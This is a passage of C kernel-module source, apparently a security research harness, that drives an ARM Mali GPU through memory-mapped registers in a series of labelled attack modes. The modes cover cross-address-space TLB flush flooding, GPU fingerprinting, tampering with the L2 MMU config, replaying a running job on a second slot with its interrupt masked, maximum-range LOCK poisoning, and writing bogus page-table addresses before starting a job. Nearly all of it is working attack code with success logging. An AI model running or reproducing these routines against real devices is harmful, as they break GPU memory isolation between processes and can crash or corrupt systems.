		p23_poll_task = kthread_run(mali_p23_fault_poller, NULL,
					    "mali_p23_fault");
		if (IS_ERR(p23_poll_task)) {
			ret = PTR_ERR(p23_poll_task);
			p23_poll_task = NULL;
			mmio_check_fail("attack_va_poller_start", ret, "");
			return ret;
		}
		mmio_check("attack_va_poller_started",
			   "window_ms=%u delay_us=%u scan_as_count=%u",
			   p23_poll_ms, p23_poll_delay_us, p23_scan_as_count);
		break;
	}

	case ATTACK_CROSS_AS_TLB_INV: {
		unsigned int as_count;
		unsigned int active = 0;
		unsigned int attempts = 0;
		unsigned int i;
		unsigned int as;
		unsigned int loop;
		unsigned int completed = 0;
		unsigned int skipped = 0;
		unsigned int timeouts = 0;
		unsigned int loops = max(mmu_stress_loops, 1U);
		unsigned int expected;
		unsigned int selected_as[16];
		u64 selected_transtab[16];
		u32 live_mask = 0;
		unsigned long deadline;
		u64 transtab = 0;

		if (target_as > 14) {
			mmio_check_fail("attack", -EINVAL,
					"target_as=%u leaves fewer than two AS slots",
					target_as);
			return -EINVAL;
		}

		as_count = destructive_as_count ? destructive_as_count : 1;
		if (as_count < 2 || as_count > 16 - target_as) {
			mmio_check_fail("attack", -EINVAL,
					"cross-AS mode requires count=2..%u, got=%u",
					16 - target_as, as_count);
			return -EINVAL;
		}
		if (loops > ~0U / as_count) {
			mmio_check_fail("attack", -EOVERFLOW,
					"cross-AS operation count overflow: count=%u loops=%u",
					as_count, loops);
			return -EOVERFLOW;
		}
		if (!cross_as_discovery_ms || cross_as_discovery_ms > 10000 ||
		    cross_as_discovery_delay_us > 1000000) {
			mmio_check_fail("attack_mmu_cross_as_args", -EINVAL,
					"discovery_ms=%u discovery_delay_us=%u",
					cross_as_discovery_ms,
					cross_as_discovery_delay_us);
			return -EINVAL;
		}

		expected = as_count * loops;
		deadline = jiffies + msecs_to_jiffies(cross_as_discovery_ms);
		do {
			active = 0;
			skipped = 0;
			live_mask = 0;
			for (i = target_as; i < 16 && active < as_count; i++) {
				ret = mali_mmio_read64_stable(win,
					MMU_AS_REG_ABS(i, AS_TRANSTAB_LO), &transtab);
				if (ret)
					return ret;
				if (!transtab) {
					skipped++;
					continue;
				}
				selected_as[active] = i;
				selected_transtab[active] = transtab;
				live_mask |= BIT(i);
				active++;
			}
			attempts++;
			if (active == as_count || time_after_eq(jiffies, deadline))
				break;
			if (cross_as_discovery_delay_us)
				usleep_range(cross_as_discovery_delay_us,
					cross_as_discovery_delay_us +
					max(10U, cross_as_discovery_delay_us / 4));
			else
				cond_resched();
		} while (1);

		if (active != as_count) {
			mmio_check("attack_mmu_sequence_complete",
				   "mode=12 scan_start=%u requested_as=%u active_as=%u loops=%u completed=0 expected=%u skipped=%u timeouts=0",
				   target_as, as_count, active, loops, expected, skipped);
			mmio_check_fail("attack_mmu_cross_as_precondition", -ENODATA,
					"active_as=%u requested_as=%u live_mask=0x%08x attempts=%u completed=0",
					active, as_count, live_mask, attempts);
			return -ENODATA;
		}

		for (i = 0; i < as_count; i++) {
			ret = mali_mmio_read64_stable(win,
				MMU_AS_REG_ABS(selected_as[i], AS_TRANSTAB_LO),
				&transtab);
			if (ret || !transtab || transtab != selected_transtab[i]) {
				mmio_check_fail("attack_mmu_cross_as_revalidate",
						ret ?: -EAGAIN,
						"AS[%u] discovered=0x%016llx observed=0x%016llx completed=0",
						selected_as[i], selected_transtab[i], transtab);
				return ret ?: -EAGAIN;
			}
		}
		mmio_check("attack_mmu_cross_as_ready",
			   "active_as=%u requested_as=%u live_mask=0x%08x attempts=%u",
			   active, as_count, live_mask, attempts);

		for (i = 0; i < as_count; i++) {
			as = selected_as[i];
			mmio_check("attack_mmu_cross_as_target",
				   "AS[%u] TRANSTAB=0x%016llx target=%u/%u",
				   as, selected_transtab[i], i + 1, as_count);
			for (loop = 0; loop < loops; loop++) {
				ret = mali_mmio_lock_flush(win, as,
					AS_LOCKADDR_MAX_256TIB, &timeouts);
				if (ret)
					break;
				completed++;
			}
			if (ret)
				break;
		}
		mmio_check("attack_mmu_sequence_complete",
			   "mode=12 scan_start=%u requested_as=%u active_as=%u loops=%u completed=%u expected=%u skipped=%u timeouts=%u opcode=FLUSH_MEM",
			   target_as, as_count, active, loops, completed, expected,
			   skipped, timeouts);
		if (ret)
			return ret;
		if (completed != expected || timeouts) {
			mmio_check_fail("attack_mmu_cross_as_confirmed", -ENODATA,
					"active_as=%u requested_as=%u completed=%u expected=%u timeouts=%u",
					active, as_count, completed, expected, timeouts);
			return -ENODATA;
		}
		mmio_check("attack_mmu_cross_as_confirmed",
			   "mode=12 active_as=%u requested_as=%u completed=%u expected=%u timeouts=%u",
			   active, as_count, completed, expected, timeouts);
		break;
	}

	case ATTACK_GPU_FINGERPRINT: {
		u32 gpu_id;
		u32 l2_features;
		u32 core_features;
		u32 tiler_features;
		u32 mem_features;
		u32 mmu_features;
		u32 as_present;
		u32 js_present;
		u32 max_threads;
		u32 max_workgroup;
		u32 max_barrier;
		u32 thread_features;
		u32 coherency_features;
		u64 shader_present;
		u64 tiler_present;
		u64 l2_present;
		unsigned int js;

		mmio_check("attack_fingerprint_begin", "reading GPU topology");

		ret = mali_mmio_read32_checked(win, MALI_REG_GPU_ID, &gpu_id);
		ret |= mali_mmio_read32_checked(win, MALI_REG_GPU_L2_FEATURES,
						&l2_features);
		ret |= mali_mmio_read32_checked(win, MALI_REG_GPU_CORE_FEATURES,
						&core_features);
		ret |= mali_mmio_read32_checked(win, MALI_REG_GPU_TILER_FEATURES,
						&tiler_features);
		ret |= mali_mmio_read32_checked(win, MALI_REG_GPU_MEM_FEATURES,
						&mem_features);
		ret |= mali_mmio_read32_checked(win, MALI_REG_GPU_MMU_FEATURES,
						&mmu_features);
		ret |= mali_mmio_read32_checked(win, MALI_REG_AS_PRESENT, &as_present);
		ret |= mali_mmio_read32_checked(win, MALI_REG_JS_PRESENT, &js_present);
		ret |= mali_mmio_read32_checked(win,
			MALI_REG_GPU_THREAD_MAX_THREADS, &max_threads);
		ret |= mali_mmio_read32_checked(win,
			MALI_REG_GPU_THREAD_MAX_WORKGROUP_SIZE, &max_workgroup);
		ret |= mali_mmio_read32_checked(win,
			MALI_REG_GPU_THREAD_MAX_BARRIER_SIZE, &max_barrier);
		ret |= mali_mmio_read32_checked(win,
			MALI_REG_GPU_THREAD_FEATURES, &thread_features);
		ret |= mali_mmio_read32_checked(win,
			MALI_REG_GPU_COHERENCY_FEATURES, &coherency_features);
		ret |= mali_mmio_read64_checked(win, MALI_REG_SHADER_PRESENT,
						&shader_present);
		ret |= mali_mmio_read64_checked(win, MALI_REG_TILER_PRESENT,
						&tiler_present);
		ret |= mali_mmio_read64_checked(win, MALI_REG_L2_PRESENT,
						&l2_present);
		if (ret) {
			mmio_check_fail("attack_fingerprint_read", ret, "");
			return ret;
		}

		for (js = 0; js < 16; js++) {
			u32 feat_offset = JS_FEATURES_BASE +
					  js * JS_FEATURES_STRIDE;
			u32 features;

			if (!(js_present & BIT(js)))
				continue;

			ret = mali_mmio_read32_checked(win, feat_offset,
						       &features);
			if (ret) {
				mmio_check_fail("attack_js_features", ret,
						"js=%u", js);
				return ret;
			}
			mmio_check("attack_js_features", "JS[%u] FEATURES="
				   "0x%08x", js, features);
		}

		mmio_check("attack_fingerprint_complete",
			   "GPU_ID=0x%08x L2_FEATURES=0x%08x CORE_FEATURES=0x%08x TILER_FEATURES=0x%08x MEM_FEATURES=0x%08x MMU_FEATURES=0x%08x AS_PRESENT=0x%08x JS_PRESENT=0x%08x SHADER_PRESENT=0x%016llx TILER_PRESENT=0x%016llx L2_PRESENT=0x%016llx THREAD_MAX_THREADS=%u THREAD_MAX_WORKGROUP=%u THREAD_MAX_BARRIER=%u THREAD_FEATURES=0x%08x COHERENCY_FEATURES=0x%08x",
			   gpu_id, l2_features, core_features, tiler_features,
			   mem_features, mmu_features, as_present, js_present,
			   shader_present, tiler_present, l2_present, max_threads,
			   max_workgroup, max_barrier, thread_features,
			   coherency_features);
		break;
	}

	case ATTACK_SHADER_READY_READ: {
		u64 values[9] = { 0 };
		u64 previous[9] = { 0 };
		u64 seen[9] = { 0 };
		const u32 offsets[9] = {
			MALI_REG_SHADER_READY_LO, MALI_REG_TILER_READY_LO,
			MALI_REG_L2_READY_LO, MALI_REG_SHADER_PWRTRANS_LO,
			MALI_REG_TILER_PWRTRANS_LO, MALI_REG_L2_PWRTRANS_LO,
			MALI_REG_SHADER_PWRACTIVE_LO,
			MALI_REG_TILER_PWRACTIVE_LO,
			MALI_REG_L2_PWRACTIVE_LO,
		};
		unsigned int samples = max(pm_sample_count, 1U);
		unsigned int transitions = 0;
		unsigned int sample;
		unsigned int reg;

		for (sample = 0; sample < samples; sample++) {
			for (reg = 0; reg < ARRAY_SIZE(offsets); reg++) {
				ret = mali_mmio_read64_stable(win, offsets[reg],
							      &values[reg]);
				if (ret) {
					mmio_check_fail("attack_pm_sample", ret,
							"sample=%u reg=%u", sample, reg);
					return ret;
				}
				seen[reg] |= values[reg];
				if (sample && values[reg] != previous[reg])
					transitions++;
				previous[reg] = values[reg];
			}
			if (pm_sample_delay_us && sample + 1 < samples)
				usleep_range(pm_sample_delay_us,
					      pm_sample_delay_us + max(10U,
								pm_sample_delay_us / 4));
		}

		mmio_check("attack_pm_sample_summary",
			   "samples=%u delay_us=%u transitions=%u READY_SEEN=0x%016llx/0x%016llx/0x%016llx PWRTRANS_SEEN=0x%016llx/0x%016llx/0x%016llx PWRACTIVE_SEEN=0x%016llx/0x%016llx/0x%016llx LAST_READY=0x%016llx/0x%016llx/0x%016llx",
			   samples, pm_sample_delay_us, transitions, seen[0], seen[1],
			   seen[2], seen[3], seen[4], seen[5], seen[6], seen[7],
			   seen[8], values[0], values[1], values[2]);
		break;
	}

	case ATTACK_L2_CONFIG_TAMPER: {
		u32 original;
		u32 tampered;
		u32 observed;
		const u32 aid_mask = GENMASK(27, 24);

		if (l2_aid_limit > 3) {
			mmio_check_fail("attack_l2_config_args", -EINVAL,
					"l2_aid_limit=%u", l2_aid_limit);
			return -EINVAL;
		}

		ret = mali_mmio_read32_checked(win, MALI_REG_L2_MMU_CONFIG,
					       &original);
		if (ret) {
			mmio_check_fail("attack_read_l2_config", ret, "");
			return ret;
		}
		mmio_check("attack_l2_config_original", "L2_MMU_CONFIG=0x%08x",
			   original);
		l2_restore_value = original;
		l2_restore_pending = true;

		tampered = (original & ~aid_mask) |
			   (l2_aid_limit << 24) | (l2_aid_limit << 26);
		ret = mali_mmio_write32_checked(win, MALI_REG_L2_MMU_CONFIG,
						tampered);
		if (ret) {
			mmio_check_fail("attack_write_l2_config", ret, "");
			return ret;
		}
		ret = mali_mmio_read32_checked(win, MALI_REG_L2_MMU_CONFIG,
						&observed);
		if (ret)
			return ret;
		mmio_check("attack_l2_config_readback",
			   "original=0x%08x requested=0x%08x observed=0x%08x aid_mask=0x%08x changed=%u matched=%u",
			   original, tampered, observed, aid_mask,
			   ((original ^ tampered) & aid_mask) != 0,
			   ((observed ^ tampered) & aid_mask) == 0);
		break;
	}

	case ATTACK_JOB_RESUBMIT: {
		u32 js_present;
		u32 source_features;
		u32 replay_features;
		u32 source_status = 0;
		u32 replay_status = 0;
		u32 js_config;
		u32 js_xaffinity;
		u32 replay_config;
		u32 observed_config;
		u32 observed_xaffinity;
		u32 replay_command_next = 0;
		u32 job_raw = 0;
		u32 isolated_job_mask;
		u32 observed_job_mask;
		u32 replay_irq_bits;
		u64 js_head = 0;
		u64 js_affinity;
		u64 replay_head = 0;
		u64 observed_head_next;
		u64 observed_affinity_next;
		unsigned int waited = 0;

		if (target_js > 15 || job_resubmit_replay_js > 15 ||
		    target_js == job_resubmit_replay_js) {
			mmio_check_fail("attack_resubmit_args", -EINVAL,
					"source_js=%u replay_js=%u",
					target_js, job_resubmit_replay_js);
			return -EINVAL;
		}

		if (!job_resubmit_poll_timeout_us ||
		    job_resubmit_poll_timeout_us > 1000000) {
			mmio_check_fail("attack_resubmit_args", -EINVAL,
					"poll_timeout_us=%u",
					job_resubmit_poll_timeout_us);
			return -EINVAL;
		}

		replay_irq_bits = (u32)JOB_IRQ_SLOT_MASK(job_resubmit_replay_js);
		ret = mali_mmio_read32_checked(win, MALI_REG_JS_PRESENT, &js_present);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JS_FEATURES_BASE + target_js * JS_FEATURES_STRIDE,
				&source_features);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JS_FEATURES_BASE +
				job_resubmit_replay_js * JS_FEATURES_STRIDE,
				&replay_features);
		if (ret) {
			mmio_check_fail("attack_resubmit_features", ret,
					"source_js=%u replay_js=%u",
					target_js, job_resubmit_replay_js);
			return ret;
		}
		if (!(js_present & BIT(target_js)) ||
		    !(js_present & BIT(job_resubmit_replay_js)) ||
		    !(source_features & JS_FEATURE_COMPUTE_JOB) ||
		    !(replay_features & JS_FEATURE_COMPUTE_JOB)) {
			mmio_check_fail("attack_resubmit_features", -EOPNOTSUPP,
					"JS_PRESENT=0x%08x source_js=%u features=0x%08x replay_js=%u features=0x%08x compute_required=1",
					js_present, target_js, source_features,
					job_resubmit_replay_js, replay_features);
			return -EOPNOTSUPP;
		}
		mmio_check("attack_resubmit_features",
			   "JS_PRESENT=0x%08x source_js=%u features=0x%08x replay_js=%u features=0x%08x compute_compatible=1",
			   js_present, target_js, source_features,
			   job_resubmit_replay_js, replay_features);

		do {
			ret = mali_mmio_read64_stable(win,
				JOB_SLOT_REG_ABS(target_js, JS_HEAD_LO), &js_head);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_SLOT_REG_ABS(target_js, JS_STATUS),
					&source_status);
			if (!ret)
				ret = mali_mmio_read64_stable(win,
					JOB_SLOT_REG_ABS(job_resubmit_replay_js,
							     JS_HEAD_LO),
					&replay_head);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_SLOT_REG_ABS(job_resubmit_replay_js,
							     JS_STATUS),
					&replay_status);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_SLOT_REG_ABS(job_resubmit_replay_js,
							     JS_COMMAND_NEXT),
					&replay_command_next);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT,
					&job_raw);
			if (ret)
				return ret;
			if (js_head && source_status == JS_STATUS_ACTIVE &&
			    !replay_head && !replay_status && !replay_command_next &&
			    !(job_raw & replay_irq_bits))
				break;
			udelay(1);
			waited++;
		} while (waited < job_resubmit_poll_timeout_us);
		if (!js_head || source_status != JS_STATUS_ACTIVE || replay_head ||
		    replay_status || replay_command_next ||
		    (job_raw & replay_irq_bits)) {
			mmio_check_fail("attack_resubmit_window", -ENODATA,
					"source_js=%u HEAD=0x%016llx STATUS=0x%08x replay_js=%u HEAD=0x%016llx STATUS=0x%08x COMMAND_NEXT=0x%08x IRQ=0x%08x waited_us=%u",
					target_js, js_head, source_status,
					job_resubmit_replay_js, replay_head,
					replay_status, replay_command_next,
					job_raw & replay_irq_bits, waited);
			return -ENODATA;
		}

		ret = mali_mmio_read32_checked(win,
			JOB_CONTROL_BASE + JOB_IRQ_MASK,
			&p15_irq_mask_restore_job);
		if (ret) {
			mmio_check_fail("attack_resubmit_irq_snapshot", ret, "");
			return ret;
		}
		p15_source_js_active = target_js;
		p15_replay_js_active = job_resubmit_replay_js;
		p15_irq_mask_bits = replay_irq_bits;
		p15_irq_mask_restore_pending = true;
		p15_replay_started = false;
		isolated_job_mask = p15_irq_mask_restore_job & ~replay_irq_bits;
		ret = mali_mmio_write32_checked(win,
			JOB_CONTROL_BASE + JOB_IRQ_MASK, isolated_job_mask);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_CONTROL_BASE + JOB_IRQ_MASK, &observed_job_mask);
		if (ret) {
			mmio_check_fail("attack_resubmit_irq_mask", ret,
					"replay_js=%u", job_resubmit_replay_js);
			return ret;
		}
		mmio_check("attack_resubmit_irq_mask",
			   "replay_js=%u bits=0x%08x original=0x%08x requested=0x%08x observed=0x%08x matched=%u",
			   job_resubmit_replay_js, replay_irq_bits,
			   p15_irq_mask_restore_job, isolated_job_mask,
			   observed_job_mask, observed_job_mask == isolated_job_mask);
		if (observed_job_mask != isolated_job_mask)
			return -EIO;

		ret = mali_mmio_read64_stable(win,
			JOB_SLOT_REG_ABS(target_js, JS_HEAD_LO), &js_head);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_SLOT_REG_ABS(target_js, JS_STATUS),
				&source_status);
		if (!ret)
			ret = mali_mmio_read64_stable(win,
			JOB_SLOT_REG_ABS(target_js, JS_AFFINITY_LO), &js_affinity);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
			JOB_SLOT_REG_ABS(target_js, JS_CONFIG), &js_config);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
			JOB_SLOT_REG_ABS(target_js, JS_XAFFINITY), &js_xaffinity);
		if (!ret)
			ret = mali_mmio_read64_stable(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_HEAD_LO),
				&replay_head);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js, JS_STATUS),
				&replay_status);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_COMMAND_NEXT),
				&replay_command_next);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT, &job_raw);
		if (ret || !js_head || source_status != JS_STATUS_ACTIVE ||
		    !js_affinity || replay_head || replay_status ||
		    replay_command_next || (job_raw & replay_irq_bits)) {
			mmio_check_fail("attack_resubmit_state", ret ?: -ENODATA,
					"source_js=%u HEAD=0x%016llx STATUS=0x%08x AFFINITY=0x%016llx replay_js=%u HEAD=0x%016llx STATUS=0x%08x COMMAND_NEXT=0x%08x IRQ=0x%08x",
					target_js, js_head, source_status, js_affinity,
					job_resubmit_replay_js, replay_head,
					replay_status, replay_command_next,
					job_raw & replay_irq_bits);
			return ret ?: -ENODATA;
		}
		mmio_check("attack_resubmit_state",
			   "source_js=%u HEAD=0x%016llx STATUS=0x%08x AFFINITY=0x%016llx CONFIG=0x%08x XAFFINITY=0x%08x replay_js=%u idle=1",
			   target_js, js_head, source_status, js_affinity, js_config,
			   js_xaffinity, job_resubmit_replay_js);

		replay_config = (js_config ^ JS_CONFIG_JOB_CHAIN_FLAG) &
				~JS_CONFIG_ENABLE_FLUSH_REDUCTION;
		replay_config |= JS_CONFIG_DISABLE_DESCRIPTOR_WR_BK;
		ret = mali_mmio_write64_checked(win,
			JOB_SLOT_REG_ABS(job_resubmit_replay_js, JS_HEAD_NEXT_LO),
			js_head);
		if (!ret)
			ret = mali_mmio_write64_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_AFFINITY_NEXT_LO),
				js_affinity);
		if (!ret)
			ret = mali_mmio_write32_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_CONFIG_NEXT),
				replay_config);
		if (!ret)
			ret = mali_mmio_write32_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_XAFFINITY_NEXT),
				js_xaffinity);
		if (ret) {
			mmio_check_fail("attack_resubmit_program", ret,
					"source_js=%u replay_js=%u",
					target_js, job_resubmit_replay_js);
			return ret;
		}

		ret = mali_mmio_read64_checked(win,
			JOB_SLOT_REG_ABS(job_resubmit_replay_js, JS_HEAD_NEXT_LO),
			&observed_head_next);
		if (!ret)
			ret = mali_mmio_read64_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_AFFINITY_NEXT_LO),
				&observed_affinity_next);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_CONFIG_NEXT),
				&observed_config);
		if (!ret)
			ret = mali_mmio_read32_checked(win,
				JOB_SLOT_REG_ABS(job_resubmit_replay_js,
						     JS_XAFFINITY_NEXT),
				&observed_xaffinity);
		if (ret) {
			mmio_check_fail("attack_resubmit_head_readback", ret,
					"source_js=%u replay_js=%u",
					target_js, job_resubmit_replay_js);
			return ret;
		}
		mmio_check("attack_resubmit_head_readback",
			   "source_js=%u replay_js=%u head=0x%016llx/0x%016llx affinity=0x%016llx/0x%016llx config=0x%08x/0x%08x xaffinity=0x%08x/0x%08x matched=%u",
			   target_js, job_resubmit_replay_js, js_head,
			   observed_head_next, js_affinity, observed_affinity_next,
			   replay_config, observed_config, js_xaffinity,
			   observed_xaffinity,
			   observed_head_next == js_head &&
			   observed_affinity_next == js_affinity &&
			   observed_config == replay_config &&
			   observed_xaffinity == js_xaffinity);
		if (observed_head_next != js_head ||
		    observed_affinity_next != js_affinity ||
		    observed_config != replay_config ||
		    observed_xaffinity != js_xaffinity)
			return -EIO;
		ret = mali_mmio_write32_checked(win,
			JOB_SLOT_REG_ABS(job_resubmit_replay_js, JS_COMMAND_NEXT),
			JS_CMD_START);
		if (ret) {
			mmio_check_fail("attack_js_start_next", ret,
					"source_js=%u replay_js=%u",
					target_js, job_resubmit_replay_js);
			return ret;
		}
		p15_replay_started = true;
		mmio_check("attack_resubmit_cross_slot",
			   "source_js=%u replay_js=%u concurrent=1 irq_isolated=1 descriptor_writeback_disabled=1",
			   target_js, job_resubmit_replay_js);
		mmio_check("attack_resubmit_command_issued",
			   "source_js=%u replay_js=%u concurrent COMMAND_NEXT=START issued HEAD=0x%016llx CONFIG=0x%08x",
			   target_js, job_resubmit_replay_js, js_head,
			   replay_config);
		mmio_check("attack",
			   "cross-slot replay launched source_js=%u replay_js=%u; victim evidence is required to prove duplicate execution",
			   target_js, job_resubmit_replay_js);
		break;
	}

	case ATTACK_AS_LOCKADDR_POISON: {
		const u64 lockaddr = AS_LOCKADDR_MAX_256TIB;
		unsigned int as_count;
		unsigned int i;
		unsigned int as;

		if (target_as > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_as=%u out of range", target_as);
			return -EINVAL;
		}

		as_count = destructive_as_count ? destructive_as_count : 1;
		for (i = 0; i < as_count; i++) {
			as = target_as + i;
			if (as > 15)
				break;

			ret = mali_mmio_write64_checked(win,
					MMU_AS_REG_ABS(as, AS_LOCKADDR_LO),
					lockaddr);
			if (ret) {
				mmio_check_fail("attack_lockaddr_poison_write", ret,
						"as=%u", as);
				return ret;
			}
			ret = mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_COMMAND),
					AS_CMD_LOCK);
			if (ret) {
				mmio_check_fail("attack_lockaddr_lock", ret,
						"as=%u", as);
				return ret;
			}
			mmio_check("attack_lockaddr_poison",
				   "AS[%u] LOCKADDR=0x%016llx (256 TiB) LOCK issued",
				   as, lockaddr);
		}
		mmio_check("attack",
			   "maximum-range LOCK fan-out issued start=%u count=%u",
			   target_as, as_count);
		break;
	}

	case ATTACK_CONCURRENT_TJOB: {
		unsigned int as_count;
		unsigned int i;
		unsigned int as;

		if (target_as > 15 || target_js > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_as=%u target_js=%u out of range",
					target_as, target_js);
			return -EINVAL;
		}

		as_count = destructive_as_count ? destructive_as_count : 1;
		for (i = 0; i < as_count; i++) {
			as = target_as + i;
			if (as > 15)
				break;

			mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_TRANSTAB_LO),
					0xDEAD0000U);
			mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_TRANSTAB_HI),
					0U);
			mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_COMMAND),
					AS_CMD_UPDATE);
			mmio_check("attack_concurrent_as",
				   "AS[%u] TRANSTAB=0xDEAD0000 UPDATE issued", as);
		}

		mali_mmio_write32_checked(win,
				JOB_SLOT_REG_ABS(target_js, JS_COMMAND),
				JS_CMD_START);

		mmio_check("attack",
			   "TRANSTAB UPDATE fan-out followed immediately by JS[%u] START without waiting start_as=%u count=%u",
			   target_js, target_as, as_count);
		break;
	}

	default:
		mmio_check("attack", "skipped — mode=%u (no attack)", attack_mode);
		return 0;
	}

	return 0;
}

static void mali_mmio_cleanup_job_resubmit(void)
{
	u32 raw = 0;
	u32 raw_after = ~0U;
	u32 completion = 0;
	u32 status = 0;
	u32 command_next = ~0U;
	u32 observed_mask = 0;
	u64 head = 0;
	unsigned int timeout_us;
	unsigned int waited = 0;
	bool completion_seen;
	bool slot_quiesced = false;
	bool forced_stop = false;
	bool raw_cleared = false;
	bool mask_matched = false;
	int ret = 0;
	int op_ret;

	if (!p15_irq_mask_restore_pending || !mmio.base)
		return;

	timeout_us = job_resubmit_poll_timeout_us > 100000U ?
		100000U : job_resubmit_poll_timeout_us;
	if (!timeout_us)
		timeout_us = 1;
	completion_seen = !p15_replay_started;

	while (p15_replay_started && waited < timeout_us) {
		op_ret = mali_mmio_read32_checked(&mmio,
			JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT, &raw);
		if (op_ret) {
			ret = op_ret;
			break;
		}
		completion = raw & p15_irq_mask_bits;
		if (completion) {
			completion_seen = true;
			break;
		}
		op_ret = mali_mmio_read32_checked(&mmio,
			JOB_SLOT_REG_ABS(p15_replay_js_active, JS_STATUS),
			&status);
		if (op_ret) {
			ret = op_ret;
			break;
		}
		op_ret = mali_mmio_read32_checked(&mmio,
			JOB_SLOT_REG_ABS(p15_replay_js_active, JS_COMMAND_NEXT),
			&command_next);
		if (op_ret) {
			ret = op_ret;
			break;
		}
		if (status != JS_STATUS_ACTIVE && !command_next) {
			slot_quiesced = true;
			completion_seen = true;
			break;
		}
		udelay(10);
		waited += 10;
	}

	if (p15_replay_started && !completion_seen) {
		op_ret = mali_mmio_write32_checked(&mmio,
			JOB_SLOT_REG_ABS(p15_replay_js_active, JS_COMMAND),
			JS_CMD_HARD_STOP);
		if (op_ret) {
			if (!ret)
				ret = op_ret;
		} else {
			forced_stop = true;
		}
		waited = 0;
		while (!op_ret && waited < timeout_us) {
			op_ret = mali_mmio_read32_checked(&mmio,
				JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT, &raw);
			if (op_ret) {
				if (!ret)
					ret = op_ret;
				break;
			}
			completion = raw & p15_irq_mask_bits;
			if (completion) {
				completion_seen = true;
				break;
			}
			op_ret = mali_mmio_read32_checked(&mmio,
				JOB_SLOT_REG_ABS(p15_replay_js_active, JS_STATUS),
				&status);
			if (op_ret) {
				if (!ret)
					ret = op_ret;
				break;
			}
			op_ret = mali_mmio_read32_checked(&mmio,
				JOB_SLOT_REG_ABS(p15_replay_js_active,
						 JS_COMMAND_NEXT),
				&command_next);
			if (op_ret) {
				if (!ret)
					ret = op_ret;
				break;
			}
			if (status != JS_STATUS_ACTIVE && !command_next) {
				slot_quiesced = true;
				completion_seen = true;
				break;
			}
			udelay(10);
			waited += 10;
		}
	}

	op_ret = mali_mmio_read32_checked(&mmio,
		JOB_SLOT_REG_ABS(p15_replay_js_active, JS_STATUS), &status);
	if (op_ret && !ret)
		ret = op_ret;
	op_ret = mali_mmio_read64_stable(&mmio,
		JOB_SLOT_REG_ABS(p15_replay_js_active, JS_HEAD_LO), &head);
	if (op_ret && !ret)
		ret = op_ret;
	op_ret = mali_mmio_read32_checked(&mmio,
		JOB_SLOT_REG_ABS(p15_replay_js_active, JS_COMMAND_NEXT),
		&command_next);
	if (op_ret && !ret)
		ret = op_ret;
	if (!op_ret && status != JS_STATUS_ACTIVE && !command_next) {
		slot_quiesced = true;
		completion_seen = true;
	}
	op_ret = mali_mmio_read32_checked(&mmio,
		JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT, &raw);
	if (op_ret) {
		if (!ret)
			ret = op_ret;
	} else {
		completion |= raw & p15_irq_mask_bits;
		if (completion)
			completion_seen = true;
	}

	if (completion) {
		op_ret = mali_mmio_write32_checked(&mmio,
			JOB_CONTROL_BASE + JOB_IRQ_CLEAR, p15_irq_mask_bits);
		if (op_ret && !ret)
			ret = op_ret;
	}
	op_ret = mali_mmio_read32_checked(&mmio,
		JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT, &raw_after);
	if (op_ret) {
		if (!ret)
			ret = op_ret;
	} else {
		raw_cleared = !(raw_after & p15_irq_mask_bits);
	}

	op_ret = mali_mmio_write32_checked(&mmio,
		JOB_CONTROL_BASE + JOB_IRQ_MASK, p15_irq_mask_restore_job);
	if (op_ret && !ret)
		ret = op_ret;
	op_ret = mali_mmio_read32_checked(&mmio,
		JOB_CONTROL_BASE + JOB_IRQ_MASK, &observed_mask);
	if (op_ret) {
		if (!ret)
			ret = op_ret;
	} else {
		mask_matched = observed_mask == p15_irq_mask_restore_job;
	}

	if (ret || !completion_seen || !raw_cleared || !mask_matched) {
		mmio_check_fail("attack_resubmit_cleanup", ret ?: -EIO,
				"source_js=%u replay_js=%u completed=%u raw_cleared=%u mask_matched=%u started=%u completion_irq=0x%08x status=0x%08x command_next=0x%08x quiesced=%u head=0x%016llx forced_stop=%u raw_after=0x%08x requested_mask=0x%08x observed_mask=0x%08x",
				p15_source_js_active, p15_replay_js_active,
				completion_seen, raw_cleared, mask_matched,
				p15_replay_started, completion, status, command_next,
				slot_quiesced, head, forced_stop, raw_after,
				p15_irq_mask_restore_job, observed_mask);
	} else {
		mmio_check("attack_resubmit_cleanup",
			   "source_js=%u replay_js=%u completed=1 raw_cleared=1 mask_matched=1 started=%u completion_irq=0x%08x status=0x%08x command_next=0x%08x quiesced=%u head=0x%016llx forced_stop=%u raw_after=0x%08x requested_mask=0x%08x observed_mask=0x%08x",
			   p15_source_js_active, p15_replay_js_active,
			   p15_replay_started, completion, status, command_next,
			   slot_quiesced, head, forced_stop, raw_after,
			   p15_irq_mask_restore_job, observed_mask);
